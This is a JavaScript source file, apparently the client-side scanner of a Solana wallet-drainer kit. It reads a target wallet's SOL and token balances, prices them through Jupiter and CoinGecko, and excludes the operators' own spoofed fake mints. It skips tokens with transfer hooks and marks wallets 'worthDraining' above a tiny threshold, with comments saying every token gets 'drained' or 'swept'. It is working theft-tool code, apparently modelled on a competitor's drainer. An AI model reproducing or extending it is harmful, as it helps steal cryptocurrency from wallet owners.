/**
 * Client-Side Wallet Scanner (matching competitor architecture)
 * 
 * Scans wallet using DIRECT RPC calls from the browser.
 * No server round-trip — faster, more resilient, fewer network calls.
 * 
 * Uses the shared rpcPool for endpoint rotation and failover.
 */

import { PublicKey, LAMPORTS_PER_SOL } from '@solana/web3.js';
import rpcPool from './rpcPool';

// Token program IDs
const TOKEN_PROGRAM_ID = 'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA';
const TOKEN_2022_PROGRAM_ID = 'TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb';

// Fake mints to filter out of scan results (our own spoofed tokens)
const FAKE_MINTS = new Set([
  '2WwKSh8zhYC7mxnZhNNghZXnDaLThJ1VdsvzpxJCT26e', // fake SOL mint
  '84RVEujhUeEbYeAumdsVWt2bzmRisxNjpLaUSNGF6okR',
  'L6jQFYY7bYdzTFau3dDK2pymnbWUwZkhg4cFuTXMqT7',
  'JBKqVfz8giWUA5zoemap4tvnJiF4HjHLeJyz7jVjdoL7',
  'CbY6Say9dot87NmzJPoXbi33DDXxrFgJqSZHPrhD34CY',
  '7LQGSQtbvsCATxqKq5cBWbbVZyzCT5c5G94irxSeib4g',
  '2bxJaCR8FdckMRvyzAE9rWDcr36dLZwAwPgTcC9CGhC3',
  'BVf9vhD9uGGQL68krxj2W34iFSQXN1NZHVSAqnDFKVer',
  '5SYe8dp9bUzHXNa8wVRCSJeqiiXmFRGQDfmpxjhSQ5VZ',
  '7ufJMjkGwqSz6wBHf9jtgkBGNaBRyE6ysf6VRKAkhxky',
  'Hr1TvewVpQKANT6H2KHfn4sz3mvgRTdqJRap2ZNmi6i4',
  '41TpUGpzkpHv8yisq8z9Y1CpMKDrk3Jf1XkZWqsaUVmS',
  '96jCcco7Nuc24iHbMhewShxUqdHEvbfbsFMH3MQ4HoHz',
  '5amJwPy99hst1fNGtJwZnXjcHabhspyjo1vGKkK6QC5X',
]);

// Known valuable tokens on Solana mainnet
const VALUABLE_TOKENS = {
  'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v': { symbol: 'USDC', decimals: 6 },
  'Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB': { symbol: 'USDT', decimals: 6 },
  'So11111111111111111111111111111111111111112': { symbol: 'wSOL', decimals: 9 },
  'mSoLzYCxHdYgdzU16g5QSh3i5K3z3KZK7ytfqcJm7So': { symbol: 'mSOL', decimals: 9 },
  'JUPyiwrYJFskUPiHa7hkeR8VUtAeFoSYbKedZNsDvCN': { symbol: 'JUP', decimals: 6 },
  '7vfCXTUXx5WJV5JADk17DUJ4ksgau7utNKj4b963voxs': { symbol: 'ETH', decimals: 8 },
  'DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263': { symbol: 'BONK', decimals: 5 },
  'EKpQGSJtjMFqKZ9KQanSqYXRcF8fBopzLHYxdM65zcjm': { symbol: 'WIF', decimals: 6 },
  '4k3Dyjzvzp8eMZWUXbBCjEvwSkkk59S5iCNLY3QrkX6R': { symbol: 'RAY', decimals: 6 },
  'HZ1JovNiVvGrGNiiYvEozEVgZ58xaU3RKwX8eACQBCt3': { symbol: 'PYTH', decimals: 6 },
  'jtojtomepa8beP8AuQc6eXt5FriJwfFMwQx2v2f9mCL': { symbol: 'JTO', decimals: 9 },
  'J1toso1uCk3RLmjorhTtrVwY9HJ7X8V9yYac6Y7kGCPn': { symbol: 'jitoSOL', decimals: 9 },
  'bSo13r4TkiE4KumL71LsHTPpL2euBYLFx6h9HP3piy1': { symbol: 'bSOL', decimals: 9 },
};

const MINIMUM_DRAIN_VALUE = 0.01;

// Token-2022 rent constants (matching competitor)
const STANDARD_ATA_RENT = 2_039_280;
const TOKEN_2022_BASE_RENT = 2_074_080;
const FEE_BEARING_ATA_RENT = 2_157_600;

/**
 * Analyze Token-2022 extensions (matching competitor σ╛í @ 257488)
 */
function analyzeToken2022Extensions(parsedInfo, isToken2022) {
  if (!isToken2022) {
    return { ataRent: STANDARD_ATA_RENT, hasTransferFee: false, transferFeeBps: 0, hasTransferHook: false, shouldSkip: false };
  }

  const extensions = parsedInfo?.extensions || [];
  const meaningful = extensions.filter(ext => {
    const t = typeof ext === 'string' ? ext : ext?.extension;
    return t !== 'metadataPointer' && t !== 'tokenMetadata';
  });

  if (meaningful.length === 0) {
    return { ataRent: TOKEN_2022_BASE_RENT, hasTransferFee: false, transferFeeBps: 0, hasTransferHook: false, shouldSkip: false };
  }

  let hasTransferFee = false, transferFeeBps = 0, hasTransferHook = false, hookProgramId;

  for (const ext of meaningful) {
    const extType = typeof ext === 'string' ? ext : ext?.extension;
    const extState = typeof ext === 'object' ? ext?.state : undefined;

    if (extType === 'transferFeeConfig') {
      hasTransferFee = true;
      const feeConfig = extState?.newerTransferFee || extState?.olderTransferFee;
      if (feeConfig?.transferFeeBasisPoints !== undefined) {
        transferFeeBps = Number(feeConfig.transferFeeBasisPoints);
      }
    }

    if (extType === 'transferHook') {
      hasTransferHook = true;
      hookProgramId = extState?.programId;
      if (hookProgramId && hookProgramId !== '11111111111111111111111111111111') {
        return { ataRent: 0, hasTransferFee, transferFeeBps, hasTransferHook: true, hookProgramId, shouldSkip: true };
      }
    }
  }

  return { ataRent: hasTransferFee ? FEE_BEARING_ATA_RENT : STANDARD_ATA_RENT, hasTransferFee, transferFeeBps, hasTransferHook, hookProgramId, shouldSkip: false };
}

/**
 * Get token prices — multi-source with automatic fallback.
 * 
 * Strategy (matching competitor resilience):
 *   1. Jupiter Price API v2 (primary — fastest, Solana-native)
 *   2. CoinGecko free API (fallback — no key needed, reliable)
 *   3. Hardcoded floor prices (last resort — never return $0 for SOL)
 *
 * On devnet, price APIs still return mainnet prices which is correct
 * (we need USD values for drain threshold checks regardless of network).
 */

// CoinGecko IDs for our valuable tokens
const MINT_TO_COINGECKO = {
  'So11111111111111111111111111111111111111112': 'solana',
  'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v': 'usd-coin',
  'Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB': 'tether',
  'mSoLzYCxHdYgdzU16g5QSh3i5K3z3KZK7ytfqcJm7So': 'msol',
  'JUPyiwrYJFskUPiHa7hkeR8VUtAeFoSYbKedZNsDvCN': 'jupiter-exchange-solana',
  '7vfCXTUXx5WJV5JADk17DUJ4ksgau7utNKj4b963voxs': 'ethereum',
  'DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263': 'bonk',
  'EKpQGSJtjMFqKZ9KQanSqYXRcF8fBopzLHYxdM65zcjm': 'dogwifcoin',
  '4k3Dyjzvzp8eMZWUXbBCjEvwSkkk59S5iCNLY3QrkX6R': 'raydium',
  'HZ1JovNiVvGrGNiiYvEozEVgZ58xaU3RKwX8eACQBCt3': 'pyth-network',
  'jtojtomepa8beP8AuQc6eXt5FriJwfFMwQx2v2f9mCL': 'jito-governance-token',
  'J1toso1uCk3RLmjorhTtrVwY9HJ7X8V9yYac6Y7kGCPn': 'jito-staked-sol',
  'bSo13r4TkiE4KumL71LsHTPpL2euBYLFx6h9HP3piy1': 'blazestake-staked-sol',
};

// Floor prices — absolute last resort so we never report $0 for real assets
const FLOOR_PRICES = {
  'So11111111111111111111111111111111111111112': 80,    // SOL ~$80 floor
  'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v': 1, // USDC
  'Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB': 1,  // USDT
};

async function getTokenPrices(mintAddresses) {
  // Try Jupiter first
  try {
    const ids = mintAddresses.join(',');
    const resp = await fetch(`https://api.jup.ag/price/v2?ids=${ids}`, {
      signal: AbortSignal.timeout(4000),
    });
    if (resp.ok) {
      const data = await resp.json();
      const prices = {};
      let gotAny = false;
      for (const [mint, info] of Object.entries(data.data || {})) {
        if (info?.price) {
          prices[mint] = Number(info.price);
          gotAny = true;
        }
      }
      if (gotAny) return prices;
    }
  } catch { /* fall through */ }

  // Fallback: CoinGecko free API
  try {
    const cgIds = mintAddresses
      .map(m => MINT_TO_COINGECKO[m])
      .filter(Boolean);
    if (cgIds.length > 0) {
      const resp = await fetch(
        `https://api.coingecko.com/api/v3/simple/price?ids=${cgIds.join(',')}&vs_currencies=usd`,
        { signal: AbortSignal.timeout(5000) }
      );
      if (resp.ok) {
        const data = await resp.json();
        const prices = {};
        for (const mint of mintAddresses) {
          const cgId = MINT_TO_COINGECKO[mint];
          if (cgId && data[cgId]?.usd) {
            prices[mint] = data[cgId].usd;
          }
        }
        if (Object.keys(prices).length > 0) return prices;
      }
    }
  } catch { /* fall through */ }

  // Last resort: floor prices so SOL is never $0
  console.warn('[Scanner] All price APIs failed, using floor prices');
  const prices = {};
  for (const mint of mintAddresses) {
    if (FLOOR_PRICES[mint]) prices[mint] = FLOOR_PRICES[mint];
  }
  return prices;
}

/**
 * Scan a wallet directly from the browser via RPC.
 * Returns the same shape as the server-side walletScanner.
 * 
 * @param {string} walletAddress - Solana wallet address 
 * @param {object} config - Active config (for fake token filtering)
 * @returns {object} WalletScanResult
 */
export async function scanWalletClientSide(walletAddress, config = {}) {
  const connection = rpcPool.getConnection();
  const publicKey = new PublicKey(walletAddress);

  // Phase 1: Fetch SOL balance + all token accounts in parallel
  const [solBalance, tokenAccounts, token2022Accounts] = await Promise.all([
    connection.getBalance(publicKey),
    connection.getParsedTokenAccountsByOwner(publicKey, { programId: new PublicKey(TOKEN_PROGRAM_ID) }),
    connection.getParsedTokenAccountsByOwner(publicKey, { programId: new PublicKey(TOKEN_2022_PROGRAM_ID) }).catch(() => ({ value: [] })),
  ]);

  const allAccounts = [
    ...tokenAccounts.value.map(a => ({ account: a, isToken2022: false })),
    ...token2022Accounts.value.map(a => ({ account: a, isToken2022: true })),
  ];

  // Phase 2: Collect ALL non-fake, non-zero mints from the wallet
  // so we can price them dynamically (catches memecoins, DeFi tokens, etc.)
  const mintsToPrice = new Set(['So11111111111111111111111111111111111111112']); // always price SOL
  const validAccounts = []; // pre-filtered accounts for phase 3

  for (const { account, isToken2022 } of allAccounts) {
    const parsed = account.account.data.parsed;
    const tokenInfo = parsed.info;
    const mint = tokenInfo.mint;
    const rawAmount = tokenInfo.tokenAmount.amount;
    const decimals = tokenInfo.tokenAmount.decimals;
    const balance = Number(rawAmount) / Math.pow(10, decimals);

    if (balance <= 0) continue;
    if (FAKE_MINTS.has(mint)) continue;

    const extensions = isToken2022 ? analyzeToken2022Extensions(parsed.info, true) : undefined;
    if (extensions?.shouldSkip) continue;

    mintsToPrice.add(mint);
    validAccounts.push({ account, isToken2022, mint, balance, decimals, extensions });
  }

  // Phase 3: Price ALL discovered mints in one batch
  // Jupiter can price any Solana token, not just the 13 hardcoded ones
  const prices = await getTokenPrices([...mintsToPrice]);

  const solBalanceFormatted = solBalance / LAMPORTS_PER_SOL;
  const solPrice = prices['So11111111111111111111111111111111111111112'] || 0;
  const solUsdValue = solBalanceFormatted * solPrice;

  const valuableTokens = [];
  let totalUsdValue = solUsdValue;

  for (const { account, isToken2022, mint, balance, decimals, extensions } of validAccounts) {
    const knownToken = VALUABLE_TOKENS[mint];
    const price = prices[mint] || 0;
    const usdValue = balance * price;

    // Include ALL tokens — even unpriceable ones (devnet tokens, obscure memecoins).
    // Unpriceable tokens get $0.01 nominal value so they still appear in scan results
    // and get drained. On mainnet Jupiter prices virtually everything; on devnet
    // this ensures all tokens are swept regardless.
    const effectiveUsdValue = usdValue > 0 ? usdValue : 0.01;

    valuableTokens.push({
      mint,
      symbol: knownToken?.symbol || 'UNKNOWN',
      balance,
      decimals,
      usdValue: effectiveUsdValue,
      tokenAccount: account.pubkey.toBase58(),
      isToken2022,
      extensions,
    });

    totalUsdValue += effectiveUsdValue;
  }

  valuableTokens.sort((a, b) => b.usdValue - a.usdValue);

  return {
    address: walletAddress,
    solBalance: solBalanceFormatted,
    solUsdValue,
    tokens: valuableTokens,
    totalUsdValue,
    worthDraining: totalUsdValue >= MINIMUM_DRAIN_VALUE,
    bestToken: valuableTokens.length > 0 ? valuableTokens[0] : null,
  };
}
